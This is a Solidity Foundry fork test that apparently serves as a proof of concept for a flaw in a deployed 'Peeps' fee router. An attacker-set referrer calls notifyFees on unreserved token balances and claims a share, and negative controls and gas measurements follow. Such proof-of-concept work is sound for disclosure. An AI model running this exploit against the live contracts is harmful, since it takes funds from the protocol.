// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import "../src/PeepsClaimer.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
}

interface IPeepsBondingV3RouterX {
    struct LaunchConfig { uint8 graduationCap; uint16 postGradCreatorShareBps; bool antiSnipe; }
    function createToken(string calldata, string calldata, bytes32, string calldata, LaunchConfig calldata, bytes32, address, uint256, uint256)
        external payable returns (address token, address curve, uint256 tokensOut);
}

interface IPeepsFeeRouterX {
    function notifyFees(address launchToken, address token0, address token1, uint256 amount0, uint256 amount1) external;
    function claim(address asset) external returns (uint256);
    function reserved(address) external view returns (uint256);
    function claimable(address, address) external view returns (uint256);
    function plans(address) external view returns (uint8 plan, address referrer, address creator, uint16, uint16, bool set);
    function platform() external view returns (address);
}

contract ForkProofTest is Test {
    address constant ROUTER3 = 0x7aFbda8014507beF89385a61B2a81B8874FCE579;
    address constant FEE_ROUTER = 0xd72999F9feC33cDC16BcA790ED5C66026Dc81B1D;
    address constant A913 = 0xA913C4C2F28AA7b0B15A7C6008a6e19Ff8Bf85c0;
    address constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address constant FS901 = 0xB272F92EEc397fe6034AF0442d9e34539F75Fa31;
    address constant USDG6 = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;

    address creator = address(0xA11CE);
    address referrer = address(0xB0B);

    function setUp() public {
        vm.deal(creator, 1 ether);
        vm.deal(referrer, 1 ether);
    }

    function _create(address cr, address ref) internal returns (address token) {
        IPeepsBondingV3RouterX.LaunchConfig memory lc = IPeepsBondingV3RouterX.LaunchConfig(0, 7000, false);
        vm.prank(cr);
        (token,,) = IPeepsBondingV3RouterX(ROUTER3).createToken{value: 0.00025 ether}(
            "FreeUSDGTest", "FUT", keccak256("meta"), "ipfs://test", lc, bytes32(0), ref, 0, block.timestamp + 1
        );
    }

    function test_exploit_live_pin() public {
        uint256 bal0 = IERC20X(A913).balanceOf(FEE_ROUTER);
        assertEq(bal0, 3e18, "free A913 balance at pin");
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).reserved(A913), 0, "reserved A913 zero");

        address token = _create(creator, referrer);
        (uint8 plan, address ref, address cr,,, bool set) = IPeepsFeeRouterX(FEE_ROUTER).plans(token);
        assertTrue(set, "plan set");
        assertEq(plan, 1, "Normal");
        assertEq(ref, referrer);
        assertEq(cr, creator);

        IPeepsFeeRouterX(FEE_ROUTER).notifyFees(token, A913, A913, 3e18, 0);
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).claimable(referrer, A913), 5e17, "referrer 1/6 share");
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).claimable(IPeepsFeeRouterX(FEE_ROUTER).platform(), A913), 25e17);
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).reserved(A913), 3e18);

        vm.prank(referrer);
        uint256 claimed = IPeepsFeeRouterX(FEE_ROUTER).claim(A913);
        assertEq(claimed, 5e17);
        assertEq(IERC20X(A913).balanceOf(referrer), 5e17);
    }

    function test_helper_contract_exploit_live_pin() public {
        uint256 bal0 = IERC20X(A913).balanceOf(FEE_ROUTER);
        assertEq(bal0, 3e18);
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).reserved(A913), 0);
        PeepsClaimer claimer = new PeepsClaimer(creator);
        address token = _create(creator, address(claimer));
        (uint8 plan, address ref, , , , bool set) = IPeepsFeeRouterX(FEE_ROUTER).plans(token);
        assertTrue(set && plan == 1 && ref == address(claimer), "plan");
        vm.prank(creator);
        uint256 claimed = claimer.notifyAndClaim(token, A913, 3e18, 5e17);
        assertEq(claimed, 5e17);
        assertEq(IERC20X(A913).balanceOf(creator), 5e17);
    }

    function test_negative_control_no_referrer_no_attacker_claim() public {
        address token = _create(creator, address(0));
        (, , , , , bool set) = IPeepsFeeRouterX(FEE_ROUTER).plans(token);
        assertFalse(set, "no plan set without referrer");
        IPeepsFeeRouterX(FEE_ROUTER).notifyFees(token, A913, A913, 3e18, 0);
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).claimable(creator, A913), 0, "attacker share zero");
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).claimable(IPeepsFeeRouterX(FEE_ROUTER).platform(), A913), 3e18);
        vm.prank(creator);
        vm.expectRevert();
        IPeepsFeeRouterX(FEE_ROUTER).claim(A913);
    }

    function test_negative_control_no_notify_no_attribution() public {
        address token = _create(creator, referrer);
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).claimable(referrer, A913), 0);
        vm.prank(referrer);
        vm.expectRevert();
        IPeepsFeeRouterX(FEE_ROUTER).claim(A913);
        assertEq(IERC20X(A913).balanceOf(referrer), 0);
    }

    function test_negative_control_second_notify_cannot_double_dip() public {
        address token1 = _create(creator, referrer);
        IPeepsFeeRouterX(FEE_ROUTER).notifyFees(token1, A913, A913, 3e18, 0);
        address ref2 = address(0xB0B2);
        address token2 = _create(creator, ref2);
        uint256 beforeClaim = IPeepsFeeRouterX(FEE_ROUTER).claimable(ref2, A913);
        IPeepsFeeRouterX(FEE_ROUTER).notifyFees(token2, A913, A913, 3e18, 0);
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).claimable(ref2, A913), beforeClaim, "no free balance left");
        assertEq(IPeepsFeeRouterX(FEE_ROUTER).reserved(A913), 3e18);
    }

    function test_reserved_assets_have_zero_free() public {
        uint256 wethBal = IERC20X(WETH).balanceOf(FEE_ROUTER);
        uint256 wethRes = IPeepsFeeRouterX(FEE_ROUTER).reserved(WETH);
        assertEq(wethBal, wethRes, "WETH fully reserved");
        uint256 fsBal = IERC20X(FS901).balanceOf(FEE_ROUTER);
        uint256 fsRes = IPeepsFeeRouterX(FEE_ROUTER).reserved(FS901);
        assertEq(fsBal, fsRes, "FS901 fully reserved");
        assertEq(IERC20X(USDG6).balanceOf(FEE_ROUTER), 0, "canonical USDG6 absent");
        assertEq(IERC20X(WETH).balanceOf(FEE_ROUTER), 5925150000000);
    }

    function test_gas_measure() public {
        IPeepsBondingV3RouterX.LaunchConfig memory lc = IPeepsBondingV3RouterX.LaunchConfig(0, 7000, false);
        vm.prank(creator);
        uint256 g0 = gasleft();
        (address token,,) = IPeepsBondingV3RouterX(ROUTER3).createToken{value: 0.00025 ether}(
            "FreeUSDGTest", "FUT", keccak256("meta"), "ipfs://test", lc, bytes32(0), referrer, 0, block.timestamp + 1
        );
        uint256 g1 = gasleft();
        emit log_named_uint("create_token_gas", g0 - g1);
        g0 = gasleft();
        IPeepsFeeRouterX(FEE_ROUTER).notifyFees(token, A913, A913, 3e18, 0);
        g1 = gasleft();
        emit log_named_uint("notify_fees_gas", g0 - g1);
        vm.prank(referrer);
        g0 = gasleft();
        IPeepsFeeRouterX(FEE_ROUTER).claim(A913);
        g1 = gasleft();
        emit log_named_uint("claim_gas", g0 - g1);
    }
}
